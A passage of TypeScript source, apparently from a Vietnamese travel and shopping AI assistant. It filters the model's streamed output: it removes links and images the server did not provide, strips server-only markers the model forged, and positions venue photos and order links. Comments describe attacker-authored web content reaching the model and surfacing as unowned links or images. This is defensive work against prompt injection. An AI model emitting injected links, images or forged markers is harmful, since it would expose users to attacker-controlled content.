    } catch {
      return whole
    }
  })
}

/**
 * P3-F4 · Remove every PROSE link whose URL we did not give the model: a markdown link keeps its
 * label, a bare URL is removed (formatMessage auto-links bare `https://…`, so ignoring them would
 * be a bypass). Structured blocks are judged by their own policy, never by the prose rules —
 * running the bare-URL pass over CTA JSON once deleted every button's `url` on a live turn.
 * `allowed` undefined means "do not run".
 */
function stripUnownedLinks(text: string, allowed?: ReadonlySet<string>): string {
  if (!allowed) return text
  const cut = earliestMarker(text)
  // 29/10 (live, a dated Vexere train link): the model copied a long link with a space inside it ("…passenger%5Bad t%5D=2"); the markdown no
  // longer parsed and the reader saw a broken chip. A link whose target, with the whitespace taken out, is EXACTLY a link this turn gave the
  // model is joined back; anything else is left to the rules below (label kept, link dropped). Nothing new can be produced this way.
  const prose = text.slice(0, cut).replace(
    /(?<!!)\[([^\]\n]*)\]\((https?:\/\/[^)\n]*?\s[^)\n]*)\)/g,
    // The model's own token is kept and only its target's whitespace goes: no markdown is built here (retrievalArchitecture G1).
    (whole: string, _label: string, url: string) => { const joined = url.replace(/\s+/g, ''); return isGivenUrl(joined, allowed) ? whole.replace(url, joined) : whole },
  )
  const tail = text.slice(cut)
  const withLinks = prose.replace(
    /([ \t]*)(?<!!)\[([^\]]*)\]\((https?:\/\/[^\s)]+)\)/g,
    (whole: string, space: string, label: string, url: string, at: number, all: string) => {
      if (isGivenUrl(url, allowed)) return whole
      // 30/10 (localhost, Hội An): a CITATION standing after its sentence ("… đừng cố đi thuyền. [Dự báo thời tiết](https://…)") whose
      // link is not ours left its label as a line of its own ("Dự báo thời tiết"). Such a citation goes whole: a source name with
      // nothing to open is not prose. Read from the line's structure only: a sentence stop before it, nothing but punctuation after it.
      const lineStart = all.lastIndexOf('\n', at - 1) + 1
      const lineEnd = (i => (i === -1 ? all.length : i))(all.indexOf('\n', at + whole.length))
      const isTail = ENDS_SENTENCE.test(all.slice(lineStart, at)) && !/[\p{L}\p{N}]/u.test(all.slice(at + whole.length, lineEnd).replace(/(?<!!)\[[^\]]*\]\([^)]*\)/g, ' '))
      return isTail ? '' : space + label
    },
  )
  const guardedProse = withLinks.replace(
    /(\*\*|__)?(?<!\]\()(https?:\/\/[^\s<>()\\[\]]+)/g,
    (whole: string, lead: string | undefined, url: string) => {
      const trailing = url.match(/[.,;:!?*_~]+$/)?.[0] ?? ''
      const bare = trailing ? url.slice(0, -trailing.length) : url
      if (isGivenUrl(bare, allowed)) return whole
      // A removed `**url**` takes its emphasis pair with it rather than leaving a stray `**`.
      return lead && trailing.startsWith(lead) ? trailing.slice(lead.length) : (lead ?? '') + trailing
    },
  )
  return guardedProse + guardPlanLinks(guardCtaButtons(tail, allowed), allowed)
}

/**
 * The settle-path egress pass over the complete model text: un-owned images → alt text, un-given
 * links → label, structured-block destinations constrained. Run BEFORE the system injects its
 * own photos and links, so nothing the server writes is judged by it.
 */
function guardModelEgress(text: string, owned: Owned, allowed: ReadonlySet<string>): string {
  // Gate 2 F-C (C1): the model's own [TAPPY_SHOPPING] / [TAPPY_PLACES] go first. Count only, never the text.
  // CONSULT_V3 task frame: a [TAPPY_TASK] line the runtime did not already remove never reaches the client.
  const clean = stripTaskFrame(stripForgedServerMarkers(text))
  if (clean !== text) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'forged_server_marker', path: 'settle', removed: (text.match(SERVER_ONLY_TAG) ?? []).length }))
  return stripUnownedLinks(stripUnownedImages(clean, owned), allowed)
}

/** Past this many characters an unclosed `[` / `![` / scheme is prose, not a token in flight. */
const FORMING_IMAGE_LIMIT = 2048

/**
 * Where a link/image/URL token appears to still be arriving, or -1. The EARLIEST of: an unclosed
 * `[` or `![`; a scheme with no whitespace after it (a bare URL mid-flight); a structured block
 * that has begun (held whole until the stream ends so its policy sees a complete payload).
 */
function formingStart(text: string): number {
  const marker = earliestMarker(text)
  // Gate 2 F-C (C1): a forged server-only marker in the prose is held whole, with no length limit (D-FC-3).
  const forged = forgedServerMarkerHold(text.slice(0, marker))
  if (marker < text.length) return forged === -1 ? marker : forged

  const candidates: number[] = []
  const bracket = text.lastIndexOf('[')
  if (bracket !== -1 && !text.slice(bracket).includes(')')) {
    candidates.push(bracket > 0 && text[bracket - 1] === '!' ? bracket - 1 : bracket)
  }
  const scheme = Math.max(text.lastIndexOf('http://'), text.lastIndexOf('https://'))
  if (scheme !== -1 && !/[\s)]/.test(text.slice(scheme))) candidates.push(scheme)

  const from = candidates.length === 0 ? -1 : Math.min(...candidates)
  const forming = from !== -1 && text.length - from <= FORMING_IMAGE_LIMIT ? from : -1
  if (forged === -1) return forming
  return forming === -1 ? forged : Math.min(forming, forged)
}

/**
 * P3-F2 on the LIVE path — the prefix of `text` that is safe to release NOW. A live turn
 * (web_search, news, no tool at all — precisely the turns that pull in attacker-authored
 * content) has had nothing injected, so no image in it is legitimate. Works on the ACCUMULATED
 * text because a URL arrives across several deltas; withholds only a trailing, still-forming
 * token. With no `[`/`![`/scheme in the text the result is the input, byte for byte, so an
 * ordinary turn keeps its timing and frame count. Monotonic: what was releasable stays a prefix.
 */
/**
 * 30/10 (O-DEV30 Q09, B27): the model wrote "[ FOLLOWUPS ] 256GB|512GB[/FOLLOWUPS]"; every parser reads the marker exactly, so the line reached
 * the user as text and no chips came. A marker name we know with only whitespace inside its brackets IS that marker. Applied where the model's
 * text enters this filter (live release, buffered accumulation), before any parser or guard - a spaced server-only marker therefore meets the
 * forged-marker rule like an unspaced one. Anything else is returned byte for byte.
 */
export function canonicalMarkers(text: string): string {
  return text.indexOf('[') === -1 ? text : text.replace(/\[[ \t]*(\/?)[ \t]*(FOLLOWUPS|CTA_BUTTONS|TAPPY_[A-Z_]+)[ \t]*\]/g, (whole, slash: string, name: string) => (whole.length === name.length + slash.length + 2 ? whole : `[${slash}${name}]`))
}

export function releasableLiveText(
  text: string,
  endOfStream = false,
  allowedUrls?: ReadonlySet<string>,
): string {
  text = canonicalMarkers(text)
  if (!endOfStream) {
    const from = formingStart(text)
    if (from !== -1) return releasableLiveText(text.slice(0, from), true, allowedUrls)
  }
  // Gate 2 F-C (C1): the model's own server-only markers go before any other egress rule.
  const clean = stripForgedServerMarkers(text)
  const stripped = stripUnownedLinks(
    stripModelMediaInProse(clean, earliestMarker(clean)),
    allowedUrls,
  )
  const proseEnd = earliestMarker(stripped)
  const open = stripped.lastIndexOf('![', proseEnd)
  if (open === -1 || open >= proseEnd) return stripped
  if (endOfStream || stripped.length - open <= FORMING_IMAGE_LIMIT) return stripped.slice(0, open)
  return stripped
}

function stripOwnedEnrichment(places: PlaceLike[], text: string): string {
  const owned = buildOwned(places)
  // Always run: even with no owned images/links there may be an LLM-emitted TikTok
  // review line to strip (unsupported provider in V1).
  const kept = text.split('\n').filter(line => !isOwnedEnrichmentLine(line, owned))
  return stripUnvalidatedTikTokLinks(kept.join('\n'), owned).replace(/\n{3,}/g, '\n\n')
}

// The image/review/order-link markdown a place is still MISSING from the text (dedup-aware),
// WITHOUT any place-name header — the caller decides whether these lines are injected inline
// (right after the place) or wrapped under a header in the legacy trailing block.
function placeContentLines(
  p: PlaceLike,
  decodedText: string,
  dedupText: string,
  windowEnd: number,
): { lines: string[]; missingPhotoCount: number } {
  const ownName = normName(p.name as string)
  const lines: string[] = []
  // Images are checked one-by-one by exact URL, not by domain — the gallery can have several
  // gstatic.com images, and having ONE of them already in the text must not skip the other two.
  // P3-S4: this is the one place retrieved content becomes user-visible markup
  // WITHOUT passing through the model, so the structure has to be guaranteed
  // here. Photo URLs come from a merchant's own og:image and from Serper image
  // search — third-party strings — and link labels/URLs from the deterministic
  // builders. Both are encoded so a retrieved value can never close the token
  // it sits in. Encoding does not disturb the dedup below: imageUrlPresent
  // percent-decodes both sides, so the encoded and raw forms compare equal.
  // Gate 2 N2 (R-4, proposal): only a safe https photo becomes a markdown image (encoding alone admitted any scheme).
  const rawPhotos = (p.photo_urls && p.photo_urls.length > 0 ? p.photo_urls : (p.photo_url ? [p.photo_url] : [])).filter(u => isSafeHttpsUrl(u))
  const photos = rawPhotos.map(sanitizeUrlForMarkdown)
  // Universal Plan (cross-domain): ONE representative photo per place, not a
  // per-place gallery. Several places EACH with a 3-photo gallery turns a food /
  // spa / places reply into a visual catalogue — the "9-image flood" — which
  // reads as "here are N listings" instead of a decision. A single representative
  // image per place keeps the reply decision-oriented (the shopping standard),
  // while every place still keeps its order/platform links and TikTok review
  // below. Trip plans are unaffected: injectPlanPhotos already injects exactly
  // one photo per plan item and never calls this.
  const missingPhotos = photos.filter(url => !imageUrlPresent(url, decodedText)).slice(0, 1)
  // Sanitised again at the point the markup is built, even though `photos` is
  // already canonical. The call is idempotent ('%' is never encoded), so the
  // second pass costs a no-op scan and buys a LINE-LOCAL invariant: the
  // architecture guard can require every markdown token in this layer to name
  // its sanitiser, with no exemptions to keep correct as the file changes.
  for (const url of missingPhotos) lines.push(`![Ảnh địa điểm](${sanitizeUrlForMarkdown(url)})`)
  // Validated TikTok review, injected positionally like every other owned link. Re-validated
  // here so a malformed field can never reach the user even if it slipped into the tool result.
  //
  // 🔑 Kept from the release branch — the D3 side predates the validated-TikTok feature entirely.
  // The URL goes through the same sanitiser as the photo above for the same line-local reason,
  // which is the one thing this side gains from the integration.
  if (isValidTikTokContentUrl(p.tiktok_review_url)) {
    const url = p.tiktok_review_url as string
    if (!hasDomainNearName(ownName, domainOf(url), dedupText, windowEnd)) {
      // Fixed label, like the injected `![Ảnh địa điểm]` above: "Review TikTok" reads the same
      // either language and the platform name carries the meaning.
      lines.push(`🎵 [${escapeMarkdownLabel('Review TikTok')}](${sanitizeUrlForMarkdown(url)})`)
    }
  }
  const links = p.order_links || p.platform_links
  if (links && links.length > 0) {
    const missing = links.filter(l => !hasDomainNearName(ownName, domainOf(l.url), dedupText, windowEnd))
    if (missing.length > 0) {
      lines.push(missing
        .map(l => `[${escapeMarkdownLabel(l.name)}](${sanitizeUrlForMarkdown(l.url)})`)
        .join(' · '))
    }
  }
  return { lines, missingPhotoCount: missingPhotos.length }
}

// Offsets of EVERY place the reply mentions — including photo-less ones. These are
// the block boundaries for injection. (Root-cause fix: bounding a place's window by
// only the *enriched* places let a first place's gallery run past its photo-less
// neighbours all the way to the end of the message.) Index-aligned to the raw text.
function placeMentionOffsets(places: PlaceLike[], dedupText: string, headers: Header[]): number[] {
  const allNames = places.map(p => p.name || '').filter(Boolean)
  const offs: number[] = []
  for (const p of places) {
    if (!p.name) continue
    // Competitors = every OTHER place this turn. Without them a token-overlap
    // match cannot know it is contested, which is how a link landed on the wrong
    // restaurant (see headerIsContested in placeMatch.ts).
    const i = findPlaceOffset(p.name, dedupText, headers, allNames.filter(n => n !== p.name))
    if (i !== -1) offs.push(i)
  }
  return offs
}

/**
 * G3 (MEDIA_PLACEMENT_V2) — where an owned block may be INSERTED: the end of the
 * markdown block that contains the mention, never inside it.
 *
 * 🚨 `boundaryAfter` below is the DEDUP WINDOW, not an insertion point. Using it
 * for both spliced a photo into the middle of "… hoặc **B** …" whenever two venues
 * shared a sentence — 13 of 69 blocks on the 2026-09-17 mobile-path replay. The
 * window stays as it is; this decides the offset:
 *   · paragraph            → after its last non-blank line
 *   · unordered list item  → after that item's line (a following bullet starts fresh)
 *   · ordered list item    → after the WHOLE ordered list, so the Android renderer
 *                            never sees "1." … ⟨image⟩ … "2." and restarts the count
 *   · table / block quote  → after the whole table / quote
 *   · code fence           → after the closing fence
 * Capped at `textEnd` (first structured marker / end of text). Owner rules, G3 Q1.
 */
const LIST_ITEM_RE = /^\s{0,3}(?:[-*+•]|\d{1,3}[.)])\s/
const ORDERED_ITEM_RE = /^\s{0,3}\d{1,3}[.)]\s/
const CONTINUATION_RE = /^\s{2,}\S/
const TABLE_ROW_RE = /^\s*\|/
const QUOTE_RE = /^\s{0,3}>/
const FENCE_RE = /^\s{0,3}(?:```|~~~)/
function blockEndAfter(text: string, idx: number, textEnd: number): number {
  const scope = text.slice(0, textEnd)
  const lines: Array<{ start: number; end: number; s: string }> = []
  let pos = 0
  for (const raw of scope.split('\n')) { lines.push({ start: pos, end: pos + raw.length, s: raw }); pos += raw.length + 1 }
  let i = lines.findIndex(l => idx >= l.start && idx <= l.end)
  if (i === -1) return textEnd
  // Inside a code fence? Count fences above the mention.
  let open = false, openAt = -1
  for (let k = 0; k <= i; k++) if (FENCE_RE.test(lines[k].s)) { open = !open; openAt = k }
  if (open) {
    for (let k = openAt + 1; k < lines.length; k++) if (FENCE_RE.test(lines[k].s)) return Math.min(lines[k].end, textEnd)
    return textEnd
  }
  const line = lines[i].s
  const extend = (pred: (s: string) => boolean): number => { let k = i; while (k + 1 < lines.length && pred(lines[k + 1].s)) k++; return Math.min(lines[k].end, textEnd) }
  if (TABLE_ROW_RE.test(line)) return extend(s => TABLE_ROW_RE.test(s))
  if (QUOTE_RE.test(line)) return extend(s => QUOTE_RE.test(s))
  if (ORDERED_ITEM_RE.test(line)) {
    // walk back to the first item of this ordered list, then forward over the whole list
    while (i > 0 && (ORDERED_ITEM_RE.test(lines[i - 1].s) || CONTINUATION_RE.test(lines[i - 1].s))) i--
    return extend(s => ORDERED_ITEM_RE.test(s) || CONTINUATION_RE.test(s))
  }
  if (LIST_ITEM_RE.test(line)) return extend(s => CONTINUATION_RE.test(s))
  return extend(s => s.trim() !== '' && !LIST_ITEM_RE.test(s) && !TABLE_ROW_RE.test(s) && !QUOTE_RE.test(s) && !FENCE_RE.test(s))
}

// End of a place's block = the nearest mentioned-place offset AFTER it (so its links
// can't be attributed to a later place), capped at textEnd (first structured marker
// / end of text).
function boundaryAfter(ownIdx: number, mentionOffsets: number[], textEnd: number): number {
  let end = textEnd
  for (const i of mentionOffsets) if (i > ownIdx) end = Math.min(end, i)
  return end
}

// Structured, computer-parsed blocks (not free prose): the client extracts these and renders
// them itself, so we must NEVER splice image markdown inside them — doing so corrupts the
// [TAPPY_PLAN] JSON (breaking the trip brochure) or the CTA/followups markers.
const STRUCTURED_MARKERS = ['[TAPPY_PLAN]', '[CTA_BUTTONS]', '[FOLLOWUPS]']

/**
 * Gate 2 F-C (C1, proposal): [TAPPY_SHOPPING] / [TAPPY_PLACES] are written by the SERVER only (early send, `markerSuffix`) and
 * never pass through here. The model's own copy is removed from its text before anything is released: every client parser takes
 * the first block, and the iOS / Android parsers match case-insensitively and read `[TAPPY_PLACES]{…}` with no closing tag.
 */
// CONSULT_V3 layouts (17/10): [TAPPY_MEDIA] (news pictures / Wikipedia card) is server-only too — the model's copy is removed the same way.
const SERVER_ONLY_TAG = /\[\/?TAPPY_(?:SHOPPING|PLACES|MEDIA)\]/gi
const SERVER_ONLY_TAGS = ['[tappy_shopping]', '[/tappy_shopping]', '[tappy_places]', '[/tappy_places]', '[tappy_media]', '[/tappy_media]']

/** End (exclusive) of the one JSON object that starts at `from` (after whitespace) and balances, or -1. */
function balancedObjectEnd(text: string, from: number): number {
  let i = from
  while (i < text.length && /\s/.test(text[i])) i++
  if (text[i] !== '{') return -1
  let depth = 0
  let inString = false
  let escaped = false
  for (let j = i; j < text.length; j++) {
    const c = text[j]
    if (escaped) { escaped = false; continue }
    if (c === '\\') { escaped = true; continue }
    if (c === '"') { inString = !inString; continue }
    if (inString) continue
    if (c === '{') depth++
    else if (c === '}' && --depth === 0) return j + 1
  }
  return -1
}

/**
 * Where the live / progressive release must stop for a server-only marker in `prose`, or -1 (Gate 2 F-C, F3). From the FIRST
 * server-only tag — opening or closing, any case — nothing is released until the stream ends, when the whole text is stripped
 * once, as on the settle path (no length limit, D-FC-3). A released prefix therefore never holds part of a forged block, so a
 * block closing later can neither leak its middle nor take back text already sent. Otherwise: a trailing prefix of a tag.
 */
function forgedServerMarkerHold(prose: string): number {
  const lower = prose.toLowerCase()
  const first = lower.search(/\[\/?tappy_(?:shopping|places|media)\]/)
  if (first !== -1) return first
  const lb = lower.lastIndexOf('[')
  if (lb === -1) return -1
  const tail = lower.slice(lb)
  return SERVER_ONLY_TAGS.some(t => t.length > tail.length && t.startsWith(tail)) ? lb : -1
}

/**
 * Remove every server-only marker the model wrote. In the prose (before the first structured block): a closed block goes whole;
 * a lone closing tag goes; an unclosed opening goes with the one balanced JSON object after it, and when no such object bounds
 * it, everything from the tag to the end of the model text goes (D-FC-1). Inside / after a structured block only the tags go —
 * a tag holds no `"` or `\`, so a JSON string it sat in stays valid (D-FC-2).
 */
function stripForgedServerMarkers(text: string): string {
  if (!/\[\/?tappy_(?:shopping|places|media)\]/i.test(text)) return text
  const cut = earliestMarker(text)
  let prose = text.slice(0, cut)
  let tail = text.slice(cut)
  prose = prose.replace(/\[(TAPPY_(?:SHOPPING|PLACES|MEDIA))\][\s\S]*?\[\/\1\]/gi, '')
  prose = prose.replace(/\[\/TAPPY_(?:SHOPPING|PLACES|MEDIA)\]/gi, '')
  for (let m = /\[TAPPY_(?:SHOPPING|PLACES|MEDIA)\]/i.exec(prose); m; m = /\[TAPPY_(?:SHOPPING|PLACES|MEDIA)\]/i.exec(prose)) {
    const end = balancedObjectEnd(prose, m.index + m[0].length)
    if (end === -1) { prose = prose.slice(0, m.index); tail = ''; break }
    prose = prose.slice(0, m.index) + prose.slice(end)
  }
  return prose + tail.replace(SERVER_ONLY_TAG, '')
}

/** Letters and punctuation-free, so no sentence/clause/number guard can match or split it. */
const PLAN_BODY_TOKEN = '⁣TAPPYPLANBODY⁣'

/**
 * Hide each closed [TAPPY_PLAN] body from the prose guards; `restore` puts it back byte-for-byte.
 * A guard that dropped the token's line entirely does not lose the plan: the block is re-appended.
 */
/**
 * Which venue a consult plan's cost line is about, and that venue's own price band. The plan's "**Mình chọn: X**"
 * wins; else the card's first recommendation. The band is the one whose venue name matches — none matches → no band
 * (the line then says "chưa có giá — hỏi quán" for the chosen venue instead of pricing another one).
 */
export function planCostSubject(text: string, fallbackName: string | null, bands: ReadonlyMap<string, PriceBand>, candidates: readonly string[] = []): { name: string | null; band: PriceBand | null } {
  const fold = (x: string) => x.normalize('NFD').replace(/[\u0300-\u036f]/g, '').replace(/đ/gi, 'd').toLowerCase().replace(/[^a-z0-9]+/g, ' ').trim()
  const stated = /\*\*Mình chọn:\s*([^*\n]+?)\*\*/.exec(text)?.[1]?.trim() ?? null
  // No "Mình chọn" line: the settled pick only when the PLAN names it; otherwise the venue the plan does name, first
  // in the text (Luna 30/09 §7 a: ENT-3 plan for BIBO KIDS priced "KHU VUI CHƠI TRẺ EM"; E1-G5 plan for A Xỉu priced
  // "Cơm Ngon Hà Nội" — both the thread's earlier pick, not the plan's venue).
  const body = ` ${fold(text.replace(/\[(TAPPY_PLAN|CTA_BUTTONS|FOLLOWUPS)\][\s\S]*?\[\/\1\]/g, ''))} `
  // Words that never identify ONE venue: its kind, and places (a district in the plan must not pick a venue by it).
  const GENERIC = /^(?:quan|nha|hang|an|ngon|karaoke|spa|cafe|ca|phe|khu|vui|choi|tre|em|the|bar|pub|salon|nail|tiem|hotel|khach|san|com|bun|pho|lau|nuong|massage|goi|dau|duong|sinh|va|cua|thu|duc|go|vap|binh|thanh|tan|phu|nhuan|hoan|kiem|cau|giay|dong|da|ha|noi|sai|gon|hcm|tp|nang|tay|ho|district|saigon|hanoi|cn|chi|nhanh|co|so)$/
  // …and everyday words that fold into a name ("Gia Đình" = "giả định" in "Mình giả định", replay E1-G5 30/09).
  const COMMON = /^(?:gia|dinh|gan|bay|bac|nam|re|moi|lon|nho|dep|xin|ngay|dem|toi|sang|trua|chieu|nguoi|ban|minh|mon|viet|nhat|han|thai|tphcm|vietnam)$/
  const distinctive = (w: string) => w.length >= 4 && !/\d/.test(w) && !GENERIC.test(w) && !COMMON.test(w)
  const wholeAt = (n: string): number => { const f = fold(n); return f.length < 3 ? -1 : body.indexOf(` ${f} `) }
  // A plan writes the short name ("BIBO KIDS" for "KHU VUI CHƠI TRẺ EM BIBO KIDS QUẬN 9 - THỦ ĐỨC"): two consecutive
  // words of the name, one of them distinctive. Used only when no name is written in full.
  const partAt = (n: string): number => {
    const w = fold(n).split(' ')
    let best = -1
    for (let i = 0; i + 1 < w.length; i++) {
      if (!distinctive(w[i]) && !distinctive(w[i + 1])) continue
      const at = body.indexOf(` ${w[i]} ${w[i + 1]} `)
      if (at >= 0 && (best < 0 || at < best)) best = at
    }
    return best
  }
  let name = stated ?? fallbackName
  if (!stated) {
    const pool = [...new Set([...candidates, ...bands.keys()])].filter(Boolean)
    const earliest = (at: (n: string) => number) => pool.map(n => ({ n, at: at(n) })).filter(x => x.at >= 0).sort((a, b) => a.at - b.at)[0]?.n ?? null
    if (fallbackName && wholeAt(fallbackName) >= 0) name = fallbackName
    else name = earliest(wholeAt) ?? (fallbackName && partAt(fallbackName) >= 0 ? fallbackName : null) ?? earliest(partAt) ?? fallbackName
  }
  if (!name) return { name: null, band: [...bands.values()][0] ?? null }
  const want = fold(name)
  for (const [venue, band] of bands) {
    const v = fold(venue)
    if (v.length >= 3 && want.length >= 3 && (v === want || v.includes(want) || want.includes(v))) return { name, band }
  }
  return { name, band: null }
}

export function maskPlanBody(text: string): { text: string; restore: (guarded: string) => string } {
  const bodies: string[] = []
  const masked = text.replace(/\[TAPPY_PLAN\]([\s\S]*?)\[\/TAPPY_PLAN\]/g, (_m, body: string) => {
    bodies.push(body)
    return `[TAPPY_PLAN]${PLAN_BODY_TOKEN}${bodies.length - 1}${PLAN_BODY_TOKEN}[/TAPPY_PLAN]`
  })
  if (bodies.length === 0) return { text, restore: g => g }
  return {
    text: masked,
    restore: (guarded: string) => {
      let out = guarded
      bodies.forEach((body, i) => {
        const token = `${PLAN_BODY_TOKEN}${i}${PLAN_BODY_TOKEN}`
        if (out.includes(token)) out = out.replace(token, () => body)
        else out = `${out.replace(/\s+$/, '')}\n\n[TAPPY_PLAN]${body}[/TAPPY_PLAN]`
      })
      // A guard that kept the token but lost a marker around it: normalise to one intact block.
      return out.replace(new RegExp(`(?:\\[TAPPY_PLAN\\])?${PLAN_BODY_TOKEN}\\d+${PLAN_BODY_TOKEN}(?:\\[\\/TAPPY_PLAN\\])?`, 'g'), '')
    },
  }
}

// Offset of the earliest structured-block marker (or end of text) — the hard upper bound for
// where positional injection may write.
function earliestMarker(text: string): number {
  let end = text.length
  for (const m of STRUCTURED_MARKERS) {
    const i = text.indexOf(m)
    if (i !== -1 && i < end) end = i
  }
  return end
}

// Add each matched place's representative photo to its plan item INSIDE the [TAPPY_PLAN]
// JSON, so TripPlanCard renders a thumbnail per item (no trailing image block for plans).
// Edits the PARSED object then re-serializes — never string-splices markdown into the JSON.
// A plan item with no place match (transport, "dự phòng"…) simply gets no photo. If the JSON
// can't be parsed or nothing matches, the text is returned unchanged (no photos, no crash).
function injectPlanPhotos(places: PlaceLike[], fullText: string): string {
  const open = '[TAPPY_PLAN]'
  const close = '[/TAPPY_PLAN]'
  const start = fullText.indexOf(open)
  const end = fullText.indexOf(close)
  if (start === -1 || end === -1 || end < start) return fullText

  let plan: { days?: Array<{ items?: Array<{ name?: string; photo_url?: string }> }> }
  try {
    plan = JSON.parse(fullText.slice(start + open.length, end).trim())
  } catch {
    return fullText // malformed JSON — leave it for the client to handle, never corrupt it
  }
  if (!plan || !Array.isArray(plan.days)) return fullText

  // name → first photo, from the tool's places
  const photoByName = new Map<string, string>()
  for (const p of places) {
    if (!p.name) continue
    const photo = (p.photo_urls && p.photo_urls.length > 0 ? p.photo_urls[0] : p.photo_url)
    // Gate 2 N2 (D-N2, proposal): a plan item's photo is written only as a safe https URL.
    if (photo && isSafeHttpsUrl(photo)) photoByName.set(normName(p.name), photo)
  }
  if (photoByName.size === 0) return fullText

  let changed = false
  for (const day of plan.days) {
    if (!Array.isArray(day?.items)) continue
    for (const item of day.items) {
      if (!item?.name || item.photo_url) continue
      const key = normName(item.name)
      let photo = photoByName.get(key)
      if (!photo) {
        for (const [n, url] of photoByName) {
          if (n.length >= 4 && (key.includes(n) || n.includes(key))) { photo = url; break }
        }
      }
      if (photo) { item.photo_url = photo; changed = true }
    }
  }
  if (!changed) return fullText

  return fullText.slice(0, start) + open + '\n' + JSON.stringify(plan) + '\n' + fullText.slice(end)
}

// POSITION-AWARE injection: the app owns enrichment layout. It (1) STRIPS any
// enrichment the LLM wrote itself, then (2) rebuilds the assistant text with each
// place's image/review/order-link markdown inserted IMMEDIATELY AFTER that place's
// own block — bounded by the NEXT MENTIONED PLACE (photo-less ones included) / the
// first structured marker / end of text — so photos stay grouped with their place
// instead of piling up in one trailing block, regardless of what the model emitted.
const hasLinks = (p: PlaceLike) =>
  !!((p.order_links && p.order_links.length > 0) || (p.platform_links && p.platform_links.length > 0))

/** A validated TikTok review is enrichment in its own right — same reasoning as the B4 finding
 *  below: a place that has only this must still reach the injector, or the link is silently lost
 *  for every place without a photo or an order link. */
const hasTikTok = (p: PlaceLike) => isValidTikTokContentUrl(p.tiktok_review_url)

/**
 * Which places will actually receive enrichment, given the finished reply — and
 * therefore the only ones worth resolving photos for (B7-A).
 *
 * Mirrors what the injector below does, so selection and injection cannot drift:
 * a [TAPPY_PLAN] reply enriches every place matching a plan ITEM (6-10 is normal
 * and must not be capped), while ordinary prose enriches at most 3.
 */
/**
 * How many places may be sent for a BILLED photo lookup.
 *
 * 🚨 THIS USED TO BE THE ONLY RULE, AND IT COST FIVE OF EIGHT CARDS THEIR IMAGE.
 * The card renders up to `MAX_ITEMS` (8) entities; this capped photo resolution
 * at 3, chosen by which places the PROSE happened to name. Measured across four
 * domains: 3/6, 3/8, 3/8 — the shortfall was structural, not provider coverage.
 *
 * 🔑 THE CAP NOW APPLIES ONLY TO PLACES THAT STILL NEED A PAID LOOKUP. Serper
 * `/maps` returns `thumbnailUrl` WITH the place record, so a `/maps`-sourced turn
 * arrives with photos already attached and spends nothing here. What remains is
 * the genuine gap — an OSM row, or a `/maps` row the provider gave no thumbnail
 * for — and those are worth the call precisely because nothing else will fill
 * them. Raised to the card's own ceiling so the two stop disagreeing.
 */
// A1(d) 2026-09-20: the fold shows THREE cards (CARDS_SHOWN); the five behind "Xem thêm" are not
// on screen, so a billed lookup for them is a photo nobody sees. Measured on hotel turns (rows
// without a thumbnail): 8 Serper image calls per turn, 5 of them for hidden cards — 15 credits vs
// 10, and 0.5–1 s of wall time. Named places still come first, so a reply naming #5 keeps its photo.
const PHOTO_ENRICHMENT_LIMIT = 3

export interface SelectPlacesOptions {
  /**
   * The names of the cards the client RENDERS above the fold (≤ CARDS_SHOWN), in card order
   * (`renderedFoldNames`). Omitted ⇒ the pre-2026-09-29 selection, unchanged.
   */
  cardNames?: readonly string[]
}

export function selectPlacesNeedingEnrichment(places: PlaceLike[], fullText: string, opts: SelectPlacesOptions = {}): PlaceLike[] {
  // A place that already HAS a photo is not a candidate for a billed lookup —
  // this is the single highest-volume Serper call in the product, and paying for
  // an image we were handed for free is pure waste.
  const named = places.filter(p => p.name && !hasPhoto(p))
  if (named.length === 0) return []

  if (fullText.includes('[TAPPY_PLAN]')) {
    const itemNames = planItemNames(fullText)
    if (itemNames.length === 0) return []
    return named.filter(p => itemNames.some(item => namesMatch(item, normName(p.name as string))))
  }

  const text = fullText
  const normRaw = normalizeVN(text.toLowerCase())
  // Same alignment guard the injector uses; without it offsets are meaningless,
  // so fall back to the leading places rather than guessing.
  if (normRaw.length !== text.length) return named.slice(0, PHOTO_ENRICHMENT_LIMIT)
  const dedupText = normRaw.slice(0, earliestMarker(text))
  const headers = proseHeaders(dedupText)
  const rivals = named.map(p => (p.name as string) || '').filter(Boolean)
  const mentioned = named.filter(p => findPlaceOffset(p.name as string, dedupText, headers, rivals.filter(n => n !== p.name)) !== -1)
  /**
   * Prose-named places first, then everything else that still lacks an image —
   * the card shows them all, so "the model did not mention it" is not a reason
   * for a card entry to be blank. Bounded by PHOTO_ENRICHMENT_LIMIT.
   */
  const rest = named.filter(p => !mentioned.includes(p))
  return [...mentioned, ...visibleRest(places, rest, dedupText, headers, opts.cardNames)].slice(0, PHOTO_ENRICHMENT_LIMIT)
}

/**
 * 🔑 COST (2026-09-29, owner rule "only what is shown pays"). The "rest" slots used to go to the
 * photo-less rows in PROVIDER order, whether or not they are among the three cards rendered above
 * the fold. Measured on the spa pick replay (SPA-1 t2): both /images calls of the turn bought
 * photos for the two Klook listing rows — one of them card #3 (seen), the other item #4, behind
 * "Xem thêm" (not seen): 1 credit per such turn for an image nobody sees.
 *
 * Now, when the reply names at least one venue, a rest slot goes only to a card above the fold
 * (`cardNames`, card order). Where a photo is SHOWN is unchanged:
 *   · the card (web) shows the fold — every fold card without a photo is still resolved;
 *   · the injector (clients without the card) places photos next to the venues the prose NAMES —
 *     those are `mentioned` above, untouched;
 *   · the injector's trailing block for UNNAMED rows runs only when the prose names no venue at
 *     all — that case keeps the old provider-order rest, exactly as before.
 * Without `cardNames` (no place card this turn) the old selection stands.
 */
function visibleRest(
  places: PlaceLike[],
  rest: PlaceLike[],
  dedupText: string,
  headers: ReturnType<typeof proseHeaders>,
  cardNames: readonly string[] | undefined,
): PlaceLike[] {
  // No place card this turn (shopping, hotels without recommendations, a caller that passes no
  // fold): the pre-2026-09-29 selection, unchanged.
  if (rest.length === 0 || !cardNames) return rest
  const all = places.map(p => (p.name as string) || '').filter(Boolean)
  const anyNamed = all.some(n => findPlaceOffset(n, dedupText, headers, all.filter(o => o !== n)) !== -1)
  if (!anyNamed) return rest
  const key = (s: string) => s.trim().toLowerCase()
  const order = new Map(cardNames.map((n, i) => [key(n), i]))
  return rest
    .filter(p => order.has(key(p.name as string)))
    .sort((a, b) => order.get(key(a.name as string))! - order.get(key(b.name as string))!)
}

/**
 * The venues the reply NAMED (prose order), then the engine's order, CARDS_SHOWN of them — the set
 * the TikTok lookup asks about and the `picked` ids the card is given. One function for the card
